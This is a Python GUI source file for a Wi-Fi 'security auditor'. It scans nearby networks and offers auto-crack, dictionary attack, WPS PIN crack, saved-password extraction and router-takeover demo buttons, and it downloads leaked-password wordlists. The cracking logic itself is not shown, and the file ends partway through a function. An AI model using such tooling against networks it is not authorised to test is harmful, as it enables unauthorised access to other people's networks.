#!/usr/bin/env python3
"""
Network Security Auditor & Remediation Tool
Workflow: Scan networks -> Select target -> Analyze deeply
"""

import tkinter as tk
from tkinter import ttk, scrolledtext, messagebox, filedialog
import subprocess
import json
import os
import re
import math
import hashlib
import sqlite3
from datetime import datetime
from pathlib import Path
import threading
import urllib.request
import urllib.error

class NetworkSecurityAuditor:
    def __init__(self, root):
        self.root = root
        self.root.title("Network Security Auditor & Remediation Tool")
        self.root.geometry("1200x800")
        self.root.configure(bg="#2c3e50")

        # State
        self.scanned_networks = []
        self.selected_network = None
        self.analyzed_networks = []

        # Wordlist directory
        self.wordlist_dir = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'wordlists')
        os.makedirs(self.wordlist_dir, exist_ok=True)

        # Modules
        self.wifi_scanner = WiFiSecurityScanner()
        self.password_analyzer = PasswordStrengthAnalyzer()
        self.password_recovery = PasswordRecoveryTool()
        self.wordlist_manager = WordlistManager(self.wordlist_dir)
        self.hibp_checker = HIBPChecker()
        self.active_recovery = ActivePasswordRecovery(self.wordlist_manager)
        self.wps_scanner = WPSVulnerabilityScanner()
        self.crack_estimator = PasswordCrackEstimator()
        self.dictionary_attacker = DictionaryAttackSimulator(self.wordlist_manager)
        self.manual_analyzer = ManualNetworkAnalyzer()
        self.breach_checker = PasswordBreachChecker()
        self.router_checker = RouterConfigurationChecker()
        self.device_scanner = NetworkDeviceScanner()
        self.attack_detector = AdvancedAttackDetector()
        self.standards_checker = SecurityStandardsChecker()
        self.attack_demo = AttackDemo(self.wordlist_manager)
        self.remediation_reporter = RemediationReportGenerator()
        self.report_generator = SecurityReportGenerator()
        self.remediation_engine = RemediationEngine()

        self.create_gui()

    # =========================================================================
    # GUI
    # =========================================================================

    def create_gui(self):
        main_frame = tk.Frame(self.root, bg="#2c3e50")
        main_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)

        # --- Header ---
        header_frame = tk.Frame(main_frame, bg="#34495e", height=80)
        header_frame.pack(fill=tk.X, pady=(0, 10))
        header_frame.pack_propagate(False)

        tk.Label(header_frame, text="Network Security Auditor",
                 font=("Arial", 22, "bold"), bg="#34495e", fg="#ecf0f1").pack(side=tk.LEFT, padx=20, pady=20)

        self.selected_label = tk.Label(header_frame,
            text="No network selected - Run WiFi Scan first",
            font=("Arial", 11), bg="#e74c3c", fg="white", padx=15, pady=5)
        self.selected_label.pack(side=tk.RIGHT, padx=20, pady=20)

        # --- Content ---
        content_frame = tk.Frame(main_frame, bg="#2c3e50")
        content_frame.pack(fill=tk.BOTH, expand=True)

        # Scrollable Sidebar
        sidebar_container = tk.Frame(content_frame, bg="#34495e", width=260)
        sidebar_container.pack(side=tk.LEFT, fill=tk.Y, padx=(0, 10))
        sidebar_container.pack_propagate(False)

        sidebar_canvas = tk.Canvas(sidebar_container, bg="#34495e", width=250, highlightthickness=0)
        sidebar_scrollbar = tk.Scrollbar(sidebar_container, orient=tk.VERTICAL, command=sidebar_canvas.yview)
        sidebar_canvas.configure(yscrollcommand=sidebar_scrollbar.set)

        sidebar = tk.Frame(sidebar_canvas, bg="#34495e")
        sidebar.bind("<Configure>", lambda e: sidebar_canvas.configure(scrollregion=sidebar_canvas.bbox("all")))

        sidebar_canvas.create_window((0, 0), window=sidebar, anchor=tk.NW, width=240)
        sidebar_canvas.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)
        sidebar_scrollbar.pack(side=tk.RIGHT, fill=tk.Y)

        # Mouse wheel scrolling
        def _on_mousewheel(event):
            sidebar_canvas.yview_scroll(int(-1*(event.delta/120)), "units")
        sidebar_canvas.bind_all("<MouseWheel>", _on_mousewheel, add="+")

        def _section(title, color):
            tk.Label(sidebar, text=title, font=("Arial", 10, "bold"),
                    bg="#34495e", fg=color).pack(pady=(12, 3), anchor=tk.W, padx=12)

        def _btn(text, cmd, bg="#2980b9", bold=False):
            tk.Button(sidebar, text=text, command=cmd,
                      font=("Arial", 10, "bold" if bold else "normal"), bg=bg, fg="white",
                      relief=tk.FLAT, padx=10, pady=4, cursor="hand2").pack(fill=tk.X, padx=8, pady=1)

        _section("STEP 1: DISCOVER", "#3498db")
        _btn("📡 Scan WiFi Networks", self.run_wifi_scan, "#3498db", True)
        _btn("🎯 Select Network", self.show_network_selector, "#2ecc71")

        _section("STEP 2: ANALYZE", "#e67e22")
        _btn("🚀 AUTO-CRACK Password", self.run_active_recovery, "#e74c3c", True)
        _btn("📥 Manage Wordlists", self.run_wordlist_manager, "#e67e22")
        _btn("🔑 Saved Password Check", self.run_password_recovery)
        _btn("🔓 WPS Vulnerability", self.run_wps_scan)
        _btn("⚡ Crack Time Estimate", self.run_crack_estimator)
        _btn("📖 Dictionary Attack Test", self.run_dictionary_attack)
        _btn("🔍 Deep Password Analysis", self.run_password_analysis)
        _btn("🌐 Router Config", self.run_router_check)
        _btn("📱 Connected Devices", self.run_device_scan)

        _section("STEP 3: MY NETWORKS", "#9b59b6")
        _btn("🖊️ Analyze My Network", self.run_manual_analysis, "#8e44ad")
        _btn("🔎 Breach Database Check", self.run_breach_check, "#8e44ad")
        _btn("📊 All Networks Scorecard", self.run_scorecard, "#8e44ad")

        _section("STEP 4: ATTACKS", "#c0392b")
        _btn("⚔️ Attack Surface Scan", self.run_attack_surface, "#c0392b")
        _btn("📐 Security Standards", self.run_standards_check, "#c0392b")

        _section("🎬 LIVE ATTACK DEMOS", "#e74c3c")
        _btn("🔓 Demo: WPS PIN Crack", self.run_demo_wps, "#e74c3c", True)
        _btn("📖 Demo: Dictionary Attack", self.run_demo_dictionary, "#e74c3c")
        _btn("💾 Demo: Extract Saved Pwd", self.run_demo_extract, "#e74c3c")
        _btn("🌐 Demo: Router Takeover", self.run_demo_router, "#e74c3c")
        _btn("▶️  RUN ALL DEMOS", self.run_demo_all, "#c0392b", True)

        _section("STEP 5: REPORT", "#27ae60")
        _btn("📊 Full Security Audit", self.run_full_audit, "#27ae60", True)
        _btn("📝 Remediation Report", self.run_remediation_report, "#e67e22", True)
        _btn("🛡️ Remediation Guide", self.show_remediation)
        _btn("📋 Export Report", self.generate_report)

        # Bottom padding
        tk.Label(sidebar, text="", bg="#34495e").pack(pady=5)

        # Content area
        self.content_area = tk.Frame(content_frame, bg="#ecf0f1", relief=tk.RAISED, bd=2)
        self.content_area.pack(side=tk.RIGHT, fill=tk.BOTH, expand=True)

        self.results_text = scrolledtext.ScrolledText(self.content_area,
                                                      font=("Consolas", 10),
                                                      bg="#2c3e50", fg="#ecf0f1",
                                                      wrap=tk.WORD, cursor="arrow")
        self.results_text.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)

        # Status bar
        self.status_bar = tk.Label(main_frame, text="Ready - Click 'Scan WiFi Networks' to begin",
                                   font=("Arial", 10), bg="#27ae60", fg="white", relief=tk.SUNKEN)
        self.status_bar.pack(fill=tk.X, pady=(10, 0))

        self.show_welcome()

    def show_welcome(self):
        self.clear_results()
        self.append_results("""
╔══════════════════════════════════════════════════════════════════════════════╗
║                      NETWORK SECURITY AUDITOR                                  ║
╚══════════════════════════════════════════════════════════════════════════════╝

WORKFLOW:
  STEP 1  →  Click "Scan WiFi Networks" to discover all nearby networks
  STEP 2  →  Click "Select Network" to pick which one to analyze
  STEP 3  →  Run analysis modules on the SELECTED network only
  STEP 4  →  Generate report & apply remediation fixes

QUICK START: Click 'Scan WiFi Networks' in the sidebar to begin.
""")

    def update_status(self, msg):
        self.status_bar.config(text=msg)
        self.root.update()

    def append_results(self, text):
        self.results_text.insert(tk.END, text + "\n")
        self.results_text.see(tk.END)
        self.root.update()

    def clear_results(self):
        self.results_text.delete(1.0, tk.END)

    def update_selected_indicator(self):
        if self.selected_network:
            ssid = self.selected_network.get('ssid', 'Unknown')
            self.selected_label.config(
                text=f"SELECTED: {ssid}",
                bg="#27ae60", fg="white")
        else:
            self.selected_label.config(
                text="No network selected - Run WiFi Scan first",
                bg="#e74c3c", fg="white")

    def _needs_selection(self):
        if not self.selected_network:
            self.append_results("❌ No network selected.")
            self.append_results("   First: Click 'Scan WiFi Networks'")
            self.append_results("   Then:  Click 'Select Network' to pick one")
            return False
        return True

    # =========================================================================
    # STEP 1: SCAN
    # =========================================================================

    def run_wifi_scan(self):
        self.clear_results()
        self.update_status("Scanning WiFi networks...")
        self.append_results("📡 SCANNING WIFI NETWORKS...\n")

        def worker():
            try:
                result = subprocess.run(['netsh', 'wlan', 'show', 'networks', 'mode=bssid'],
                                      capture_output=True, text=True)
                if result.returncode != 0:
                    self.append_results("❌ Scan failed. Run as Administrator.")
                    self.update_status("Scan failed")
                    return

                self.scanned_networks = self.wifi_scanner.parse_networks(result.stdout)
                report = self.wifi_scanner.format_scan_report(self.scanned_networks)
                self.append_results(report)

                if self.scanned_networks:
                    self.append_results(f"\n{'─'*70}")
                    self.append_results(f"\n✅ Found {len(self.scanned_networks)} networks")
                    self.append_results(f"\n👉 NEXT: Click 'Select Network' to choose which one to analyze")
                    self.update_status(f"Scan complete - {len(self.scanned_networks)} networks found")
                else:
                    self.append_results("\n❌ No networks found")
                    self.update_status("No networks found")
            except Exception as e:
                self.append_results(f"❌ Error: {str(e)}")
                self.update_status("Scan failed")

        threading.Thread(target=worker, daemon=True).start()

    # =========================================================================
    # STEP 2: SELECT
    # =========================================================================

    def show_network_selector(self):
        if not self.scanned_networks:
            self.clear_results()
            self.append_results("❌ No networks scanned yet.\n")
            self.append_results("👉 First click 'Scan WiFi Networks' to discover networks.")
            self.update_status("Scan first")
            return

        self.clear_results()
        self.append_results("🎯 SELECT NETWORK TO ANALYZE\n" + "="*60 + "\n")

        # Show the scanned networks
        self.append_results(self.wifi_scanner.format_scan_report(self.scanned_networks))

        # Create selection dialog
        dialog = tk.Toplevel(self.root)
        dialog.title("Select Network")
        dialog.geometry("550x350")
        dialog.configure(bg="#34495e")
        dialog.transient(self.root)
        dialog.grab_set()

        tk.Label(dialog, text="🎯 Select Network to Analyze",
                 font=("Arial", 14, "bold"), bg="#34495e", fg="#ecf0f1").pack(pady=15)

        tk.Label(dialog, text="Choose which network to focus all analysis on:",
                 font=("Arial", 10), bg="#34495e", fg="#bdc3c7").pack()

        # Build dropdown
        choices = []
        for i, net in enumerate(self.scanned_networks):
            ssid = net.get('ssid', 'Unknown')
            auth = net.get('authentication', 'Unknown')
            bssids = net.get('bssids', [])
            signal = bssids[0].get('signal', 'N/A') if bssids else 'N/A'
            rating, icon = self.wifi_scanner.get_security_rating(net)
            choices.append(f"{i+1}. {ssid}  |  {auth}  |  Signal: {signal}  |  {icon} {rating}")

        selected_var = tk.StringVar()
        if choices:
            selected_var.set(choices[0])

        combo = ttk.Combobox(dialog, textvariable=selected_var, values=choices,
                            state="readonly", width=60, font=("Consolas", 10))
        combo.pack(pady=15)

        def select():
            idx = choices.index(selected_var.get())
            self.selected_network = self.scanned_networks[idx]
            ssid = self.selected_network.get('ssid', 'Unknown')
            dialog.destroy()

            self.clear_results()
            self.append_results(f"🎯 SELECTED NETWORK: {ssid}\n" + "="*60)
            self.append_results(self.wifi_scanner.format_single_network(self.selected_network))
            self.append_results(f"\n✅ Now all analysis modules will focus on: {ssid}")
            self.append_results(f"\n👉 NEXT: Run any analysis module from the sidebar (Step 2)")
            self.update_selected_indicator()
            self.update_status(f"Selected: {ssid} - Ready for analysis")

        tk.Button(dialog, text="✅ Select This Network", command=select,
                 font=("Arial", 12, "bold"), bg="#27ae60", fg="white",
                 padx=25, pady=8).pack(pady=10)

        tk.Button(dialog, text="❌ Clear Selection (Analyze All)", command=lambda: self._clear_selection(dialog),
                 font=("Arial", 10), bg="#e74c3c", fg="white",
                 padx=15, pady=5).pack(pady=5)

    def _clear_selection(self, dialog=None):
        self.selected_network = None
        if dialog:
            dialog.destroy()
        self.clear_results()
        self.append_results("❌ Selection cleared. No network selected.")
        self.append_results("👉 Click 'Select Network' to pick one, or 'Scan WiFi Networks' to re-scan.")
        self.update_selected_indicator()
        self.update_status("No network selected")

    # =========================================================================
    # STEP 3: ANALYZE (all focused on selected network)
    # =========================================================================

    def run_active_recovery(self):
        """Auto-crack: actively try to recover the password without user input"""
        self.clear_results()
        if not self._needs_selection(): return
        ssid = self.selected_network.get('ssid', 'Unknown')
        self.update_status(f"Actively trying to recover password for: {ssid}...")
        self.append_results(f"🚀 AUTO-CRACK: Actively recovering password\n{'='*60}\n")
        self.append_results(f"Target: {ssid}")
        self.append_results(f"Wordlist: {self.wordlist_manager.count()} passwords loaded")
        self.append_results(f"⚠️  Only do this on networks YOU OWN\n")

        def worker():
            try:
                result = self.active_recovery.crack_password(self.selected_network, self.append_results)
                self.append_results(result)
                self.update_status("Active recovery complete")
            except Exception as e:
                self.append_results(f"❌ Error: {str(e)}")
                self.update_status("Recovery failed")

        threading.Thread(target=worker, daemon=True).start()

    def run_wordlist_manager(self):
        """Download/refresh wordlists from public sources"""
        self.clear_results()
        self.update_status("Wordlist Manager...")
        self.append_results("📥 WORDLIST MANAGER\n" + "="*60 + "\n")
        self.append_results(f"Wordlist directory: {self.wordlist_dir}")
        self.append_results(f"Currently loaded: {self.wordlist_manager.count()} passwords\n")

        dialog = tk.Toplevel(self.root)
        dialog.title("Wordlist Manager")
        dialog.geometry("550x400")
        dialog.configure(bg="#34495e")
        dialog.transient(self.root)
        dialog.grab_set()

        tk.Label(dialog, text="📥 Password Wordlist Manager",
                 font=("Arial", 14, "bold"), bg="#34495e", fg="#ecf0f1").pack(pady=15)

        tk.Label(dialog, text="Download real password dictionaries used by attackers:",
                 font=("Arial", 10), bg="#34495e", fg="#bdc3c7").pack()

        # Show DB stats
        stats = self.wordlist_manager.get_stats()
        tk.Label(dialog, text=f"Database: {stats['total']:,} unique passwords | {len(stats['sources'])} sources",
                 font=("Arial", 10, "bold"), bg="#34495e", fg="#2ecc71").pack(pady=5)

        if stats['sources']:
            tk.Label(dialog, text="Imported sources:", font=("Arial", 9),
                    bg="#34495e", fg="#bdc3c7").pack()
            for src_name, count, updated in stats['sources']:
                tk.Label(dialog, text=f"  • {src_name}: {count:,} passwords (updated: {updated})",
                        font=("Arial", 9), bg="#34495e", fg="#95a5a6").pack()

        tk.Label(dialog, text="\nDownload password dictionaries:", font=("Arial", 11, "bold"),
                bg="#34495e", fg="#ecf0f1").pack(pady=(10,5))

        sources = [
            ("SecLists Top 10K", "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/10k-most-common.txt", "SecLists-10K"),
            ("SecLists Top 100K", "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/100k-most-common.txt", "SecLists-100K"),
            ("SecLists Top 1M", "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/Common-Credentials/10-million-password-list-top-1000000.txt", "SecLists-1M"),
            ("DarkWeb 2017 Top 10K", "https://raw.githubusercontent.com/danielmiessler/SecLists/master/Passwords/darkweb2017-top10000.txt", "DarkWeb-2017"),
        ]

        def download_source(name, url, source_name):
            self.append_results(f"\n⬇️  {name}...")
            def w():
                try:
                    count = self.wordlist_manager.download_wordlist(url, source_name, self.append_results)
                    self.append_results(f"   ✅ DB now has {count:,} passwords")
                    self.update_status(f"Imported {name}")
                except Exception as e:
                    self.append_results(f"   ❌ Failed: {str(e)[:100]}")
                    self.update_status(f"Failed: {name}")
            threading.Thread(target=w, daemon=True).start()

        def update_source(name, url, source_name):
            self.append_results(f"\n🔄 Updating {name}...")
            def w():
                try:
                    count = self.wordlist_manager.update_source(source_name, self.append_results)
                    self.append_results(f"   ✅ Updated: {count:,} passwords")
                    self.update_status(f"Updated {name}")
                except Exception as e:
                    self.append_results(f"   ❌ Failed: {str(e)[:100]}")
                    self.update_status(f"Update failed: {name}")
            threading.Thread(target=w, daemon=True).start()

        for name, url, source_name in sources:
            btn_frame = tk.Frame(dialog, bg="#34495e")
            btn_frame.pack(fill=tk.X, padx=20, pady=2)

            # Check if already imported
            already = any(s[0] == source_name for s in stats['sources'])

            tk.Label(btn_frame, text=name, font=("Arial", 10),
                    bg="#34495e", fg="#ecf0f1", width=20, anchor=tk.W).pack(side=tk.LEFT)

            if already:
                tk.Button(btn_frame, text="🔄 Update",
                         command=lambda n=name, u=url, s=source_name: update_source(n, u, s),
                         font=("Arial", 9), bg="#f39c12", fg="white", padx=8).pack(side=tk.RIGHT)
            else:
                tk.Button(btn_frame, text="⬇️ Import",
                         command=lambda n=name, u=url, s=source_name: download_source(n, u, s),
                         font=("Arial", 9), bg="#3498db", fg="white", padx=8).pack(side=tk.RIGHT)

        tk.Label(dialog, text="\nOr load a local wordlist file:",
                 font=("Arial", 10), bg="#34495e", fg="#bdc3c7").pack(pady=(10,0))

        def load_local():
            fp = filedialog.askopenfilename(title="Select Wordlist File",
                                            filetypes=[("Text files", "*.txt"), ("All files", "*.*")])
            if fp:
                count = self.wordlist_manager.load_local_file(fp)
                self.append_results(f"\n✅ Loaded {count} passwords from: {fp}")
                self.update_status(f"Loaded {count} local passwords")
            dialog.destroy()

        tk.Button(dialog, text="📂 Load Local Wordlist File", command=load_local,
                 font=("Arial", 10), bg="#8e44ad", fg="white", padx=15, pady=5).pack(pady=10)

        tk.Label(dialog, text="\n💡 Downloaded wordlists are cached locally.",
                 font=("Arial", 9), bg="#34495e", fg="#95a5a6").pack()
        tk.Button(dialog, text="Close", command=dialog.destroy,
                 font=("Arial", 10), bg="#7f8c8d", fg="white", padx=15, pady=3).pack(pady=10)

    def run_password_recovery(self):
        self.clear_results()
        if not self._needs_selection(): return
        self.update_status("Checking saved passwords...")
        self.append_results(f"🔑 SAVED PASSWORD CHECK\n{'='*60}\n")
        self.append_results(f"Target: {self.selected_network.get('ssid')}\n")

        def worker():
            try:
                result = self.password_recovery.recover_passwords(self.selected_network)
                self.append_results(result)
                self.update_status("Password check complete")
            except Exception as e:
                self.append_results(f"❌ Error: {str(e)}")
                self.update_status("Check failed")
        threading.Thread(target=worker, daemon=True).start()

    def run_wps_scan(self):
        self.clear_results()
        if not self._needs_selection(): return
        self.update_status("Checking WPS vulnerability...")
        self.append_results(f"🔓 WPS VULNERABILITY CHECK\n{'='*60}\n")
        self.append_results(f"Target: {self.selected_network.get('ssid')}\n")

        def worker():
            try:
                result = self.wps_scanner.scan_single_network(self.selected_network)
                self.append_results(result)
                self.update_status("WPS check complete")
            except Exception as e:
                self.append_results(f"❌ Error: {str(e)}")
                self.update_status("WPS check failed")
        threading.Thread(target=worker, daemon=True).start()

    def run_crack_estimator(self):
        self.clear_results()
        if not self._needs_selection(): return
        self.update_status("Estimating crack time...")
        self.append_results(f"⚡ PASSWORD CRACK TIME ESTIMATOR\n{'='*60}\n")
        self.append_results(f"Target: {self.selected_network.get('ssid')}\n")

        dialog = tk.Toplevel(self.root)
        dialog.title("Crack Time Estimator")
        dialog.geometry("450x250")
        dialog.configure(bg="#34495e")
        dialog.transient(self.root)
        dialog.grab_set()

        tk.Label(dialog, text=f"Enter password for: {self.selected_network.get('ssid')}",
                 font=("Arial", 11), bg="#34495e", fg="#ecf0f1").pack(pady=15)
        pw_entry = tk.Entry(dialog, font=("Arial", 12), show="•", width=35)
        pw_entry.pack(pady=8)

        tk.Label(dialog, text="Attack method:",
                 font=("Arial", 10), bg="#34495e", fg="#bdc3c7").pack(pady=(10, 0))
        method_var = tk.StringVar(value="GPU (RTX 4090)")
        ttk.Combobox(dialog, textvariable=method_var,
                     values=["CPU (slow)", "GPU (RTX 4090)", "Cloud cluster", "Supercomputer"],
                     state="readonly", width=25).pack(pady=5)

        def estimate():
            pw = pw_entry.get()
            method = method_var.get()
            dialog.destroy()
            self.append_results(f"Password: {'*' * len(pw)}\n")
            def w():
                r = self.crack_estimator.estimate_crack_time(pw, method)
                self.append_results(r)
                self.update_status("Crack time estimated")
            threading.Thread(target=w, daemon=True).start()

        tk.Button(dialog, text="Estimate", command=estimate,
                  font=("Arial", 12), bg="#27ae60", fg="white").pack(pady=15)

    def run_dictionary_attack(self):
        self.clear_results()
        if not self._needs_selection(): return
        self.update_status("Simulating dictionary attack...")
        self.append_results(f"📖 DICTIONARY ATTACK SIMULATION\n{'='*60}\n")
        self.append_results(f"Target: {self.selected_network.get('ssid')}\n")

        dialog = tk.Toplevel(self.root)
        dialog.title("Dictionary Attack Simulation")
        dialog.geometry("500x300")
        dialog.configure(bg="#34495e")
        dialog.transient(self.root)
        dialog.grab_set()

        tk.Label(dialog, text=f"Enter password for: {self.selected_network.get('ssid')}",
                 font=("Arial", 11), bg="#34495e", fg="#ecf0f1").pack(pady=15)
        pw_entry = tk.Entry(dialog, font=("Arial", 12), show="•", width=35)
        pw_entry.pack(pady=8)

        tk.Label(dialog, text="Dictionary type:",
                 font=("Arial", 10), bg="#34495e", fg="#bdc3c7").pack(pady=(10, 0))
        dict_var = tk.StringVar(value="Common passwords")
        ttk.Combobox(dialog, textvariable=dict_var,
                     values=["Common passwords", "RockYou leak", "Extended dictionary", "Combined wordlists"],
                     state="readonly", width=25).pack(pady=5)

        def run_sim():
            pw = pw_entry.get()
            dt = dict_var.get()
            dialog.destroy()
            self.append_results(f"Testing: {'*' * len(pw)}\n")
            def w():
                r = self.dictionary_attacker.simulate_attack(pw, dt)
                self.append_results(r)
                self.update_status("Dictionary attack simulation complete")
            threading.Thread(target=w, daemon=True).start()

        tk.Button(dialog, text="Run Simulation", command=run_sim,
                  font=("Arial", 12), bg="#e67e22", fg="white").pack(pady=15)

    def run_password_analysis(self):
        self.clear_results()
        if not self._needs_selection(): return
        self.update_status("Analyzing password...")
        self.append_results(f"🔍 DEEP PASSWORD ANALYSIS\n{'='*60}\n")
        self.append_results(f"Target: {self.selected_network.get('ssid')}\n")

        dialog = tk.Toplevel(self.root)
        dialog.title("Password Analysis")
        dialog.geometry("400x200")
        dialog.configure(bg="#34495e")
        dialog.transient(self.root)
        dialog.grab_set()

        tk.Label(dialog, text=f"Enter password for: {self.selected_network.get('ssid')}",
                 font=("Arial", 11), bg="#34495e", fg="#ecf0f1").pack(pady=20)
        pw_entry = tk.Entry(dialog, font=("Arial", 12), show="•", width=30)
        pw_entry.pack(pady=10)

        def analyze():
            pw = pw_entry.get()
            dialog.destroy()
            self.append_results(f"Password: {'*' * len(pw)}\n")
            def w():
                r = self.password_analyzer.analyze_password(pw)
                self.append_results(r)
                self.update_status("Password analysis complete")
            threading.Thread(target=w, daemon=True).start()

        tk.Button(dialog, text="Analyze", command=analyze,
                  font=("Arial", 12), bg="#27ae60", fg="white").pack(pady=20)

    def run_router_check(self):
        self.clear_results()
        if not self._needs_selection(): return
        self.update_status("Checking router config...")
        self.append_results(f"🌐 ROUTER CONFIGURATION CHECK\n{'='*60}\n")
        self.append_results(f"Target: {self.selected_network.get('ssid')}\n")

        def worker():
            try:
                r = self.router_checker.check_configuration()
                self.append_results(r)
                self.update_status("Router check complete")
            except Exception as e:
                self.append_results(f"❌ Error: {str(e)}")
                self.update_status("Router check failed")
        threading.Thread(target=worker, daemon=True).start()

    def run_device_scan(self):
        self.clear_results()
        if not self._needs_selection(): return
        self.update_status("Scanning devices...")
        self.append_results(f"📱 CONNECTED DEVICES\n{'='*60}\n")
        self.append_results(f"Target: {self.selected_network.get('ssid')}\n")

        def worker():
            try:
                r = self.device_scanner.scan_devices()
                self.append_results(r)
                self.update_status("Device scan complete")
            except Exception as e:
                self.append_results(f"❌ Error: {str(e)}")
                self.update_status("Device scan failed")
        threading.Thread(target=worker, daemon=True).start()

    # =========================================================================
    # MY NETWORKS
    # =========================================================================

    def run_manual_analysis(self):
        self.clear_results()
        self.update_status("Manual Network Analyzer...")
        self.append_results("🖊️ ANALYZE MY NETWORK\n" + "="*60 + "\n")
        self.append_results("Enter details of ANY network YOU OWN to analyze its security.\n")

        dialog = tk.Toplevel(self.root)
        dialog.title("Analyze My Network")
        dialog.geometry("500x380")
        dialog.configure(bg="#34495e")
        dialog.transient(self.root)
        dialog.grab_set()

        tk.Label(dialog, text="Analyze Any Network You Own",
                 font=("Arial", 14, "bold"), bg="#34495e", fg="#ecf0f1").pack(pady=15)

        tk.Label(dialog, text="Network Name (SSID):",
                 font=("Arial", 11), bg="#34495e", fg="#bdc3c7").pack(pady=(10, 0))
        ssid_entry = tk.Entry(dialog, font=("Arial", 12), width=35)
        ssid_entry.pack(pady=5)

        tk.Label(dialog, text="WiFi Password:",
                 font=("Arial", 11), bg="#34495e", fg="#bdc3c7").pack(pady=(10, 0))
        pw_entry = tk.Entry(dialog, font=("Arial", 12), show="•", width=35)
        pw_entry.pack(pady=5)

        tk.Label(dialog, text="Encryption Type:",
                 font=("Arial", 11), bg="#34495e", fg="#bdc3c7").pack(pady=(10, 0))
        enc_var = tk.StringVar(value="WPA2-Personal")
        ttk.Combobox(dialog, textvariable=enc_var, width=30,
                     values=["WPA3-Personal", "WPA2-Personal", "WPA-Personal", "WEP", "Open"],
                     state="readonly").pack(pady=5)

        tk.Label(dialog, text="Router Brand:",
                 font=("Arial", 11), bg="#34495e", fg="#bdc3c7").pack(pady=(10, 0))
        brand_entry = tk.Entry(dialog, font=("Arial", 12), width=35)
        brand_entry.pack(pady=5)

        tk.Label(dialog, text="⚠️  Only analyze networks YOU OWN.",
                 font=("Arial", 9), bg="#34495e", fg="#e74c3c").pack(pady=10)

        def analyze():
            ssid = ssid_entry.get().strip()
            pw = pw_entry.get()
            enc = enc_var.get()
            brand = brand_entry.get().strip()
            dialog.destroy()
            if not ssid:
                self.append_results("❌ Please enter a network name.")
                return
            self.append_results(f"Analyzing: {ssid}\n")
            def w():
                r = self.manual_analyzer.analyze_network(ssid, pw, enc, brand)
                self.append_results(r)
                score = self.manual_analyzer.last_score
                if score:
                    self.analyzed_networks.append({'ssid': ssid, 'score': score, 'encryption': enc, 'brand': brand})
                self.update_status("Manual analysis complete")
            threading.Thread(target=w, daemon=True).start()

        tk.Button(dialog, text="🔍 Analyze Network Security", command=analyze,
                  font=("Arial", 12, "bold"), bg="#e67e22", fg="white",
                  padx=20, pady=8).pack(pady=15)

    def run_breach_check(self):
        self.clear_results()
        self.update_status("Checking breach database...")
        self.append_results("🔎 PASSWORD BREACH DATABASE CHECK\n" + "="*60 + "\n")
        self.append_results("Uses HaveIBeenPwned API (k-anonymity - your password is NEVER sent)\n")

        dialog = tk.Toplevel(self.root)
        dialog.title("Breach Database Check")
        dialog.geometry("500x300")
        dialog.configure(bg="#34495e")
        dialog.transient(self.root)
        dialog.grab_set()

        tk.Label(dialog, text="Check Password Against Real Breach Database",
                 font=("Arial", 14, "bold"), bg="#34495e", fg="#ecf0f1").pack(pady=15)
        tk.Label(dialog, text="Enter password to check:",
                 font=("Arial", 11), bg="#34495e", fg="#bdc3c7").pack(pady=(10, 0))
        pw_entry = tk.Entry(dialog, font=("Arial", 12), show="•", width=35)
        pw_entry.pack(pady=5)
        tk.Label(dialog, text="🔒 Your password is NEVER sent - only first 5 chars of SHA-1 hash",
                 font=("Arial", 9), bg="#34495e", fg="#95a5a6").pack(pady=5)
        tk.Label(dialog, text="Checks against 800M+ real breached passwords (HaveIBeenPwned)",
                 font=("Arial", 9), bg="#34495e", fg="#95a5a6").pack()

        def check():
            pw = pw_entry.get()
            dialog.destroy()
            self.append_results(f"Checking: {'*' * len(pw)}\n")
            def w():
                # Try HIBP API first
                self.append_results("Querying HaveIBeenPwned API...")
                count, info = self.hibp_checker.check_password(pw)
                if count == -1:
                    self.append_results(f"⚠️  API unavailable: {info}")
                    self.append_results("Falling back to local breach database...")
                    r = self.breach_checker.check_breach(pw, "")
                    self.append_results(r)
                elif count == 0:
                    self.append_results(f"\n✅ {info}")
                    self.append_results(f"   Password NOT found in 800M+ breached passwords")
                else:
                    self.append_results(f"\n🔴 PASSWORD FOUND IN REAL BREACHES!")
                    self.append_results(f"   {info}")
                    self.append_results(f"\n🔴 CHANGE THIS PASSWORD IMMEDIATELY!")
                    self.append_results(f"   Attackers use breach databases for credential stuffing")
                self.update_status("Breach check complete")
            threading.Thread(target=w, daemon=True).start()

        tk.Button(dialog, text="🔎 Check Real Breach Database", command=check,
                  font=("Arial", 12, "bold"), bg="#e74c3c", fg="white",
                  padx=20, pady=8).pack(pady=15)

    def run_scorecard(self):
        self.clear_results()
        self.update_status("Generating scorecard...")
        self.append_results("📊 ALL NETWORKS SCORECARD\n" + "="*60 + "\n")

        # Auto-add selected network if analyzed
        if self.selected_network:
            already = any(n.get('ssid') == self.selected_network.get('ssid') for n in self.analyzed_networks)
            if not already:
                self.append_results("💡 Selected network not yet manually analyzed. Use 'Analyze My Network' for scoring.\n")

        def worker():
            try:
                r = NetworkScorecard().generate_scorecard(self.analyzed_networks)
                self.append_results(r)
                self.update_status("Scorecard complete")
            except Exception as e:
                self.append_results(f"❌ Error: {str(e)}")
                self.update_status("Scorecard failed")
        threading.Thread(target=worker, daemon=True).start()

    # =========================================================================
    # STEP 4: FULL AUDIT & REMEDIATION
    # =========================================================================

    def run_full_audit(self):
        self.clear_results()
        if not self._needs_selection(): return
        self.update_status("Running full security audit...")
        ssid = self.selected_network.get('ssid')
        self.append_results(f"📊 FULL SECURITY AUDIT: {ssid}\n{'='*60}\n")

        def worker():
            try:
                self.append_results(f"\n📡 Step 1: Network Details\n")
                self.append_results(self.wifi_scanner.format_single_network(self.selected_network))

                self.append_results(f"\n🔑 Step 2: Saved Password Check\n")
                self.append_results(self.password_recovery.recover_passwords(self.selected_network))

                self.append_results(f"\n🔓 Step 3: WPS Vulnerability\n")
                self.append_results(self.wps_scanner.scan_single_network(self.selected_network))

                self.append_results(f"\n🌐 Step 4: Router Configuration\n")
                self.append_results(self.router_checker.check_configuration())

                self.append_results(f"\n📱 Step 5: Connected Devices\n")
                self.append_results(self.device_scanner.scan_devices())

                self.append_results(f"\n⚔️ Step 6: Attack Surface Scan\n")
